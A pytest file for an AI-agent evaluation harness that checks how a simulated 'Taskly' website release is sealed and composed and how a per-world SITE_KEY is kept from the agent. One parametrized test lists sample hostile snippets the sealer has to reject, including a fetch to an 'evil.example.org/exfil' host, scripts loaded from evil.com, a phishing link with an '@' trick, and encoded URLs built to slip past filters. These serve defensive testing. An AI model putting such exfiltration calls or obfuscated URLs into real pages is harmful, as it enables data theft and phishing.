"""Simulated website seal refusals, zero-tool adaptation, browser-only compose, and SITE_KEY isolation."""

from __future__ import annotations

import json
import shutil
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

from fi.alk import environments
from fi.alk.environments import designed
from fi.alk.harness.adaptation.profile import profile_from_file, select_mode
from fi.alk.harness.adaptation.workbench import Workbench
from fi.alk.harness.bundle_v2 import EnvironmentBundleV2, ProcessUser, SourceProcess, seal_bundle_v2
from fi.alk.harness.contract import AgentContract, how_it_runs
from fi.alk.harness.process_preflight import _FIXED_PLACEHOLDERS, PreflightError, preflight_bundle
from fi.alk.harness.process_runtime import (
    PortPlan,
    ProcessRuntimeError,
    SpawnContext,
    plan_ports,
    render_environment,
    spawn_world,
)
from fi.alk.harness.releases import (
    RELEASES_ENVIRONMENT,
    RELEASES_SUITE,
    SITE_CAPABILITY,
    SITE_SERVER,
    WORLD_MCP,
    BindingMode,
    ReleaseError,
    compose_bundle,
    load_environment_release,
    load_tools,
    seal_agent_binding,
    seal_environment_release,
    seal_run_manifest,
)

TASKLY_SOURCE = Path(environments.__file__).parent / "taskly_site"
SHA = "sha256:" + "ab" * 32


def _build_taskly_copy(tmp_path: Path) -> Path:
    dest = tmp_path / "env"
    designed.build_environment(TASKLY_SOURCE, dest)
    return dest


def _reseal_site_with(tmp_path: Path, *, mutate) -> None:
    env_dir = _build_taskly_copy(tmp_path)
    (env_dir / "release.json").unlink()
    mutate(env_dir)
    seal_environment_release(env_dir, name="taskly_site")


@pytest.mark.parametrize(
    "bad_host",
    [
        "app.taskly.dev",
        "app.taskly.com",
        "*.taskly.test",
        "localhost",
        "app.localhost",
        "127.0.0.1",
        "http://app.taskly.test",
        "app.taskly.test:8080",
        "test",
    ],
)
def test_sealer_refuses_invalid_site_host(tmp_path: Path, bad_host: str) -> None:
    def mutate(env_dir: Path) -> None:
        manifest = json.loads((env_dir / "site.json").read_text(encoding="utf-8"))
        manifest["host"] = bad_host
        (env_dir / "site.json").write_text(json.dumps(manifest), encoding="utf-8")

    with pytest.raises(ReleaseError) as exc:
        _reseal_site_with(tmp_path, mutate=mutate)
    assert exc.value.code == "site_host_invalid"


@pytest.mark.parametrize(
    "filename, snippet",
    [
        ("index.html", '<script src="https://cdn.example.com/lib.js"></script>'),
        ("app.js", 'fetch("https://evil.example.org/exfil");'),
        ("styles.css", "body { background: url(https://fonts.googleapis.com/x.css); }"),
        ("index.html", '<img src="//cdn.jsdelivr.net/logo.png">'),
        ("index.html", '<a href="https://app.taskly.test@evil.com/phish">x</a>'),
        ("app.js", 'fetch("http://[::1]/local");'),
        ("app.js", 'fetch("https://%65vil.com/exfil");'),
        ("index.html", "<script src=//evil.com/x.js></script>"),
        ("app.js", "const u = `//evil.com/x.js`;"),
        ("index.html", '<img srcset="a.png 1x, //evil.com/b.png 2x">'),
        ("index.html", '<a href="/\\evil.com/x">x</a>'),
        ("index.html", '<a href="///evil.com/x">x</a>'),
        ("index.html", '<a href="&#47;&#47;evil.com/x">x</a>'),
        ("index.html", '<a href="https&colon;//evil.com/x">x</a>'),
        ("app.js", 'fetch("http:\\\\evil.com/x");'),
        ("app.js", 'fetch("https:\\/evil.com/x");'),
    ],
)
def test_sealer_refuses_external_reference_in_site_pages(
    tmp_path: Path, filename: str, snippet: str
) -> None:
    def mutate(env_dir: Path) -> None:
        path = env_dir / "site" / filename
        path.write_text(path.read_text(encoding="utf-8") + "\n" + snippet, encoding="utf-8")

    with pytest.raises(ReleaseError) as exc:
        _reseal_site_with(tmp_path, mutate=mutate)
    assert exc.value.code == "site_external_reference"


def test_sealer_allows_js_regex_literals_in_site_scripts(tmp_path: Path) -> None:
    def add_regex_js(env_dir: Path) -> None:
        path = env_dir / "site" / "app.js"
        path.write_text(
            path.read_text(encoding="utf-8")
            + '\nfunction norm(x) { return x.replace(/\\s+/g, " ").replace(/\\d+/g, ""); }\n',
            encoding="utf-8",
        )

    _reseal_site_with(tmp_path, mutate=add_regex_js)


def test_sealer_refuses_invalid_utf8_in_site_html_and_omits_stray_files(tmp_path: Path) -> None:
    def write_bad_utf8(env_dir: Path) -> None:
        (env_dir / "site" / "bad.html").write_bytes(b"\xff\xfe<script src='https://evil.com/a.js'></script>")

    with pytest.raises(ReleaseError) as exc:
        _reseal_site_with(tmp_path / "bad_utf8", mutate=write_bad_utf8)
    assert exc.value.code == "site_external_reference"

    # Stray files (e.g. .DS_Store) are skipped by _copy_site_assets so unscanned files are never bundled.
    from fi.alk.harness.releases import _copy_site_assets

    env_dir = _build_taskly_copy(tmp_path / "stray_check")
    (env_dir / "site" / ".DS_Store").write_bytes(b"\x00\x01stray")
    dest = tmp_path / "server_out"
    dest.mkdir()
    _copy_site_assets(env_dir, dest)
    assert (dest / "site" / "index.html").is_file()
    assert not (dest / "site" / ".DS_Store").exists()


def test_sealer_refuses_unknown_api_tool_reference(tmp_path: Path) -> None:
    def mutate(env_dir: Path) -> None:
        path = env_dir / "site" / "app.js"
        path.write_text(
            path.read_text(encoding="utf-8") + "\nfetch('/api/taskly_not_a_real_tool');\n",
            encoding="utf-8",
        )

    with pytest.raises(ReleaseError) as exc:
        _reseal_site_with(tmp_path, mutate=mutate)
    assert exc.value.code == "site_tool_unknown"


def _zero_tool_declared() -> dict[str, Any]:
    return {
        "provider": "declared",
        "name": "Browser Todo Agent",
        "instructions": "Manage todos in Taskly through the browser.",
        "tools": [],
    }


def test_zero_tool_declared_agent_adapts_canonically_to_site_release_only(tmp_path: Path) -> None:
    env_dir = tmp_path / "environment"
    suite_dir = tmp_path / "suite"
    designed.build_environment(TASKLY_SOURCE, env_dir)
    designed.build_suite(TASKLY_SOURCE, suite_dir, env_dir)

    profile = profile_from_file(_zero_tool_declared())
    tools = load_tools(env_dir)

    assert select_mode(profile, tools, site_release=True) is BindingMode.CANONICAL
    assert select_mode(profile, tools, site_release=False) is BindingMode.CONVERSATION_ONLY

    wb = Workbench(
        environments=[env_dir],
        suite_root=suite_dir,
        output=tmp_path / "adapt",
        postgres_dsn="postgresql://unused/db",
        profile=profile,
    )
    assert wb.mode is BindingMode.CANONICAL
    assert wb.binding is not None
    assert wb.binding.agent_tools == []
    assert wb.alignment["unscorable"] == []
    assert wb.approval_data()["scorable"] == wb.approval_data()["total"] == 14

    # On a non-site release, a zero-tool declared agent stays CONVERSATION_ONLY and cannot seal CANONICAL.
    non_site_env = tmp_path / "non_site_env"
    shutil.copytree(env_dir, non_site_env)
    (non_site_env / "site.json").unlink()
    shutil.rmtree(non_site_env / "site")
    (non_site_env / "release.json").unlink()
    seal_environment_release(non_site_env, name="taskly_site")

    with pytest.raises(ReleaseError) as refused:
        seal_agent_binding(
            {
                "agent": profile.agent.model_dump(mode="json"),
                "mode": BindingMode.CANONICAL.value,
                "agent_tools": [],
                "tools": [],
                "fixtures": {},
                "aliases": {},
                "rendering": {},
                "prompt_changes": [],
            },
            environment_root=non_site_env,
            agent_tools=[],
        )
    assert refused.value.code == "binding_tools_differ"


def _make_browser_agent_source(root: Path) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    (root / "agent.py").write_text(
        "from http.server import BaseHTTPRequestHandler, HTTPServer\n"
        "import json, os\n"
        "class H(BaseHTTPRequestHandler):\n"
        "    def do_GET(self):\n"
        "        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')\n"
        "    def do_POST(self):\n"
        "        self.send_response(200); self.end_headers(); self.wfile.write(b'{\"reply\":\"ok\"}')\n"
        "HTTPServer(('0.0.0.0', int(os.environ.get('PORT', '8080'))), H).serve_forever()\n",
        encoding="utf-8",
    )
    return root


def _stub_postgres_proof(suite_dir: Path) -> None:
    """Mark proofs.json as runtime-proved on postgres for unit testing compose without a live PG."""
    proofs_path = suite_dir / "proofs.json"
    suite_path = suite_dir / "suite.json"
    proofs = json.loads(proofs_path.read_text(encoding="utf-8"))
    proofs["runtime"] = {
        "engine": "postgres",
        "server_version": "16.0",
        "scenarios": {key: {"holds": True} for key in proofs["scenarios"]},
    }
    proofs_path.write_text(json.dumps(proofs, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    # Update suite.json hashes and digest to stay verified.
    from fi.alk.harness.releases import SuiteReleaseV1, list_files, object_digest

    suite_raw = json.loads(suite_path.read_text(encoding="utf-8"))
    suite_raw["files"] = [record.model_dump() for record in list_files(suite_dir, "suite.json")]
    model = SuiteReleaseV1.model_validate(suite_raw)
    model = model.model_copy(update={"digest": object_digest(model)})
    suite_path.write_text(
        json.dumps(model.model_dump(mode="json", by_alias=True), indent=2) + "\n",
        encoding="utf-8",
    )


def test_compose_browser_only_agent_on_taskly_site_passes_preflight(tmp_path: Path) -> None:
    releases_root = tmp_path / "releases"
    env_tmp = tmp_path / "env_build"
    suite_dir = releases_root / RELEASES_SUITE
    designed.build_environment(TASKLY_SOURCE, env_tmp)
    designed.build_suite(TASKLY_SOURCE, suite_dir, env_tmp)
    _stub_postgres_proof(suite_dir)

    env_release = load_environment_release(env_tmp)
    env_dir = releases_root / RELEASES_ENVIRONMENT / env_release.digest.removeprefix("sha256:")
    env_dir.parent.mkdir(parents=True, exist_ok=True)
    shutil.move(str(env_tmp), str(env_dir))

    suite_raw = json.loads((suite_dir / "suite.json").read_text(encoding="utf-8"))
    profile = profile_from_file(_zero_tool_declared())
    binding = seal_agent_binding(
        {
            "agent": profile.agent.model_dump(mode="json"),
            "mode": BindingMode.CANONICAL.value,
            "agent_tools": [],
            "tools": [],
            "fixtures": {},
            "aliases": {},
            "rendering": {},
            "prompt_changes": [],
        },
        environment_root=env_dir,
        agent_tools=[],
    )
    binding_path = tmp_path / "binding.json"
    binding_path.write_text(binding.model_dump_json(indent=2), encoding="utf-8")

    manifest = seal_run_manifest(
        {
            "environment": [{"digest": env_release.digest, "name": env_release.name}],
            "suite": {"digest": suite_raw["digest"]},
            "binding": {"digest": binding.digest},
            "agent": profile.agent.model_dump(mode="json"),
            "selection": {"scenario_keys": ["add-todo-to-work-list"], "trials": 1},
            "simulator": {"llm": {"provider": "vertex", "model": "gemini-2.5-flash"}},
            "scorer": {"alk_version": "0.3.8"},
            "runtime": {"provider": "e2b", "image_name": "alk", "image_digest": "sha256:" + "1" * 64},
        }
    )
    manifest_path = tmp_path / "run_manifest.json"
    manifest_path.write_text(manifest.model_dump_json(indent=2), encoding="utf-8")

    source_dir = _make_browser_agent_source(tmp_path / "agent_src")
    job_body = {
        "job_id": "job-taskly-1",
        "run_id": "run-taskly-1",
        "execution": "hosted",
        "source": {"kind": "archive", "archive_artifact_id": "src-1"},
        "runtime": {"isolation": "dedicated_vm"},
        "agent": {
            "connector": "mcp_client",
            "config": {
                "name": "Browser Todo Agent",
                "instructions": "Manage todos in Taskly through the browser.",
                "tools": [],
            },
        },
        "metadata": {
            "code_agent": {
                "runtime": {
                    "language": "python",
                    "start_command": ["python", "agent.py"],
                    "interface": {
                        "kind": "http",
                        "port": 8080,
                        "health_path": "/health",
                        "path": "/chat",
                        "include_tools": False,
                    },
                },
                "tool_entrypoints": [],
            }
        },
    }
    job_path = tmp_path / "job.json"
    job_path.write_text(json.dumps(job_body), encoding="utf-8")

    bundle_dir = tmp_path / "bundle"
    bundle = compose_bundle(
        releases_root,
        binding_path=binding_path,
        manifest_path=manifest_path,
        job_path=job_path,
        output=bundle_dir,
        source=source_dir,
    )

    process_names = [proc.name for proc in bundle.processes]
    assert SITE_SERVER in process_names
    assert WORLD_MCP not in process_names
    assert "tool-server" not in process_names

    site_proc = next(proc for proc in bundle.processes if proc.name == SITE_SERVER)
    assert site_proc.user is ProcessUser.SVC_TOOLS
    assert site_proc.environment["SITE_KEY"] == "{{SITE_KEY}}"
    assert site_proc.depends_on == ["world-db"]
    assert SITE_CAPABILITY in bundle.capabilities
    assert any(probe.capability == SITE_CAPABILITY and probe.path == "/healthz" for probe in bundle.readiness)
    assert bundle.metadata["simulated_sites"] == [
        {
            "host": "app.taskly.test",
            "name": "Taskly",
            "capability": SITE_CAPABILITY,
            "release": env_release.digest,
            "version": "1.0",
        }
    ]

    agent_proc = next(proc for proc in bundle.processes if proc.name == bundle.runtime.control_service)
    assert agent_proc.depends_on == [SITE_SERVER]
    assert not any(key.startswith("ALK_WORLD_DOOR_") for key in agent_proc.environment)
    assert "SITE_KEY" not in agent_proc.environment

    contract = AgentContract.model_validate_json((bundle_dir / "contract.json").read_text(encoding="utf-8"))
    assert contract.tools == []
    assert "browser" in how_it_runs(contract).needs
    assert (bundle_dir / "generated" / "tool-server" / "site" / "index.html").is_file()

    # The composed bundle must pass §2e preflight cleanly.
    preflight_bundle(bundle_dir, bundle, parallelism=1, secret_refs={})


def test_site_key_placeholder_preflight_and_runtime_isolation(tmp_path: Path) -> None:
    assert "SITE_KEY" in _FIXED_PLACEHOLDERS

    tools_proc = SourceProcess(
        name="site-server",
        working_directory=".",
        source_origin="bundle",
        run_command=["python", "-m", "fi.alk.harness.site_server"],
        environment={"SITE_KEY": "{{SITE_KEY}}"},
        user=ProcessUser.SVC_TOOLS,
        depends_on=[],
    )
    agent_proc = SourceProcess(
        name="agent",
        working_directory=".",
        source_origin="repository",
        run_command=["python", "agent.py"],
        environment={"LEAKED": "{{SITE_KEY}}"},
        user=ProcessUser.SVC_AGENT,
        depends_on=[],
    )
    port_plan = PortPlan(
        ordinals={"site-server": 0, "agent": 1},
        job_shared=frozenset(),
        fixed_ports={},
        effective_instances=1,
        degraded_reason=None,
    )

    rendered = render_environment(
        tools_proc,
        world_index=0,
        world_dir=tmp_path,
        port_plan=port_plan,
        configuration_addresses={},
        site_key="per-world-key-123",
    )
    assert rendered["SITE_KEY"] == "per-world-key-123"

    # Even if a site_key is supplied, SVC_AGENT never gets it rendered.
    with pytest.raises(ProcessRuntimeError):
        render_environment(
            agent_proc,
            world_index=0,
            world_dir=tmp_path,
            port_plan=port_plan,
            configuration_addresses={},
            site_key="per-world-key-123",
        )

    # Preflight rejects {{SITE_KEY}} on an SVC_AGENT process.
    bundle_dir = tmp_path / "bad_bundle"
    bundle_dir.mkdir()
    body = {
        "schema_version": "futureagi.environment-bundle.v2",
        "digest": "sha256:" + "0" * 64,
        "name": "bad-site-key",
        "runtime": {"kind": "process", "control_service": "agent", "evidence_seam": "tool_trace"},
        "processes": [agent_proc.model_dump(mode="json")],
        "capabilities": {},
        "readiness": [],
        "files": [],
        "provenance": {"source_kind": "repository", "repository": "org/repo", "source_digest": "c" * 64},
        "metadata": {},
    }
    manifest = EnvironmentBundleV2.model_validate(body)
    manifest = manifest.model_copy(update={"digest": seal_bundle_v2(manifest)})
    (bundle_dir / "manifest.json").write_text(manifest.model_dump_json(indent=2), encoding="utf-8")
    with pytest.raises(PreflightError) as exc:
        preflight_bundle(bundle_dir, manifest, parallelism=1, secret_refs={})
    assert exc.value.code == "unknown_placeholder"


def test_spawn_world_rotates_site_key_and_withholds_from_agent(tmp_path: Path) -> None:
    site_proc = SourceProcess(
        name="site-server",
        working_directory=".",
        source_origin="bundle",
        run_command=["python", "-m", "fi.alk.harness.site_server"],
        environment={"PORT": "{{PORT_site-server}}", "SITE_KEY": "{{SITE_KEY}}"},
        user=ProcessUser.SVC_TOOLS,
        depends_on=[],
    )
    agent_proc = SourceProcess(
        name="agent",
        working_directory=".",
        source_origin="repository",
        run_command=["python", "agent.py"],
        environment={"PORT": "{{PORT_agent}}"},
        user=ProcessUser.SVC_AGENT,
        depends_on=["site-server"],
    )
    manifest = EnvironmentBundleV2.model_validate(
        {
            "schema_version": "futureagi.environment-bundle.v2",
            "digest": "sha256:" + "0" * 64,
            "name": "site-key-rotation",
            "runtime": {"kind": "process", "control_service": "agent", "evidence_seam": "tool_trace"},
            "processes": [site_proc.model_dump(mode="json"), agent_proc.model_dump(mode="json")],
            "capabilities": {
                "site": {
                    "protocol": "http",
                    "service": "site-server",
                    "container_port": 8080,
                    "configuration_name": "SITE_URL",
                }
            },
            "readiness": [],
            "files": [],
            "provenance": {"source_kind": "repository", "repository": "org/repo", "source_digest": "c" * 64},
            "metadata": {"simulated_sites": [{"host": "app.taskly.test", "capability": "site"}]},
        }
    )
    for name in ("site-server", "agent"):
        (tmp_path / "build" / name).mkdir(parents=True)

    spawned_envs: list[tuple[str, dict[str, str], dict[str, str] | None]] = []

    def fake_runner(argv, *, cwd, env, log_path, user=None, group=None, output_redactions=None):
        del argv, user, group
        spawned_envs.append((cwd.name, dict(env), dict(output_redactions) if output_redactions else None))
        return SimpleNamespace(pid=1, log_path=log_path, is_running=lambda: True, terminate=lambda: None)

    context = SpawnContext(
        work_directory=tmp_path,
        port_plan=plan_ports(manifest, instances=1),
        credentials={},
        secret_values={},
        secret_purposes={},
        runner=fake_runner,
        prober=lambda *args, **kwargs: True,
    )

    spawn_world(manifest, world_index=0, context=context)
    first_key = context.site_keys[0]
    spawn_world(manifest, world_index=0, context=context)
    second_key = context.site_keys[0]

    assert first_key and second_key and first_key != second_key
    site_envs = [(env, redactions) for name, env, redactions in spawned_envs if name == "site-server"]
    agent_envs = [(env, redactions) for name, env, redactions in spawned_envs if name == "agent"]
    assert [env["SITE_KEY"] for env, _ in site_envs] == [first_key, second_key]
    assert [redactions["SITE_KEY"] for _, redactions in site_envs if redactions] == [first_key, second_key]
    assert all("SITE_KEY" not in env for env, _ in agent_envs)
    assert all(redactions is None for _, redactions in agent_envs)
    assert all(first_key not in env.values() and second_key not in env.values() for env, _ in agent_envs)
    assert first_key in context.local_auth_redactions.values()
    assert second_key in context.local_auth_redactions.values()


def test_call_runner_impl_symmetrically_requires_sealed_seed_on_site_worlds(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import asyncio

    from fi.alk.harness import call_runner as cr
    from fi.alk.harness.job import ExecutionMode, HarnessJob
    from fi.alk.harness.process_runtime import EnvironmentRuntime, RuntimeEndpoint, RuntimeState
    from fi.alk.harness.world_snapshot import Snapshot

    bundle_dir = tmp_path / "bundle"
    bundle_dir.mkdir()
    work_dir = tmp_path / "work"
    work_dir.mkdir()
    job = HarnessJob(
        job_id="job-site-voice",
        run_id="run-site-voice",
        execution=ExecutionMode.HOSTED,
        source={
            "kind": "github",
            "visibility": "public",
            "repository": "owner/repo",
            "commit_sha": "0123456789abcdef0123456789abcdef01234567",
        },
        runtime={"isolation": "dedicated_vm"},
        agent={"connector": "livekit"},
        metadata={},
    )
    context = cr.CallRunnerContext(
        job=job,
        work_directory=work_dir,
        bundle_dir=bundle_dir,
        evidence_seam=None,
        attempt_number=1,
        source_directory=tmp_path,
        target_provider_secret_values={},
        simulator_provider_secret_values={},
    )
    runner = cr.CallRunnerImpl(SimpleNamespace(), context)  # type: ignore[arg-type]
    monkeypatch.setattr(
        "fi.alk.harness.world_snapshot.snapshot",
        lambda dsn: Snapshot(tables={"taskly_todo_items": {"t-001": {"id": "t-001"}}}, skipped=()),
    )
    runtime = EnvironmentRuntime(
        runtime_id="r-site",
        world_index=0,
        bundle_digest="sha256:" + "a" * 64,
        state=RuntimeState.READY,
        endpoints={
            "world_db": RuntimeEndpoint(
                capability="world_db", protocol="postgres", address="postgresql://localhost/w0"
            ),
            "site": RuntimeEndpoint(
                capability="site", protocol="http", address="http://127.0.0.1:18080"
            ),
        },
    )
    # No build.json sealed seed exists: CallRunnerImpl must read `unknown` (never `first_trial`) and carry reset_ms.
    start = asyncio.run(runner.before_setup(runtime, reset_ms=1450))
    assert start is not None
    assert start["state"] == "unknown"
    assert start["against"] == "sealed_seed"
    assert start["reset_ms"] == 1450
    assert runner._reset_ms[id(runtime)] == 1450
